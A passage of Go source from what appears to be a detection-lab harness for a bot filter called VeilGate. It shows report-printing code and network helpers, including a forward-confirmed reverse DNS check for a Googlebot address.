			if sigSet[f] {
				res.Problems = append(res.Problems, "unexpected signal "+f)
			}
		}
		res.Pass = len(res.Problems) == 0
		switch {
		case res.Pass:
			rep.Passed++
		case sc.Info:
		default:
			rep.Failed++
		}
		rep.Results = append(rep.Results, res)
	}
	return rep
}

func printReport(rep Report) {
	fmt.Printf("VeilGate detection lab\n  binary: %s\n  rules:  %s\n  run:    %.1fs\n\n", rep.Binary, rep.Rules, rep.DurationSec)
	fmt.Printf("%-4s %-6s %-5s %-10s %-5s %s\n", "ID", "kind", "pass", "peak", "score", "scenario")
	for _, r := range rep.Results {
		mark := "PASS"
		if !r.Pass {
			mark = "FAIL"
			if r.Info {
				mark = "info"
			}
		}
		fmt.Printf("%-4s %-6s %-5s %-10s %-5d %s\n", r.ID, r.Kind, mark, r.PeakDecision, r.PeakScore, r.Title)
		fmt.Printf("     signals: %s\n", strings.Join(r.Signals, ", "))
		for _, p := range r.Problems {
			fmt.Printf("     ✗ %s\n", p)
		}
		if r.Note != "" {
			fmt.Printf("     note: %s\n", r.Note)
		}
	}
	fmt.Printf("\n%d passed, %d failed\n", rep.Passed, rep.Failed)
}

// ---------------------------------------------------------------------------
// helpers

func freeAddr() string {
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	must(err)
	defer ln.Close()
	return ln.Addr().String()
}

func waitListening(addr string, d time.Duration) error {
	deadline := time.Now().Add(d)
	for time.Now().Before(deadline) {
		c, err := net.DialTimeout("tcp", addr, 200*time.Millisecond)
		if err == nil {
			c.Close()
			return nil
		}
		time.Sleep(100 * time.Millisecond)
	}
	return fmt.Errorf("nothing listening on %s after %s", addr, d)
}

func lastLines(s string, n int) string {
	lines := strings.Split(strings.TrimRight(s, "\n"), "\n")
	if len(lines) > n {
		lines = lines[len(lines)-n:]
	}
	return strings.Join(lines, "\n")
}

func must(err error) {
	if err != nil {
		fmt.Fprintln(os.Stderr, "detection-lab:", err)
		os.Exit(2)
	}
}

// googlebotDNSWorks reports whether 66.249.66.1 passes forward-confirmed
// reverse DNS from this machine.
func googlebotDNSWorks() bool {
	ctx, cancel := context.WithTimeout(context.Background(), 5*time.Second)
	defer cancel()
	names, err := net.DefaultResolver.LookupAddr(ctx, "66.249.66.1")
	if err != nil {
		return false
	}
	for _, n := range names {
		n = strings.TrimSuffix(strings.ToLower(n), ".")
		if !strings.HasSuffix(n, ".googlebot.com") {
			continue
		}
		addrs, err := net.DefaultResolver.LookupHost(ctx, n)
		if err != nil {
			continue
		}
		for _, a := range addrs {
			if a == "66.249.66.1" {
				return true
			}
		}
	}
	return false
}
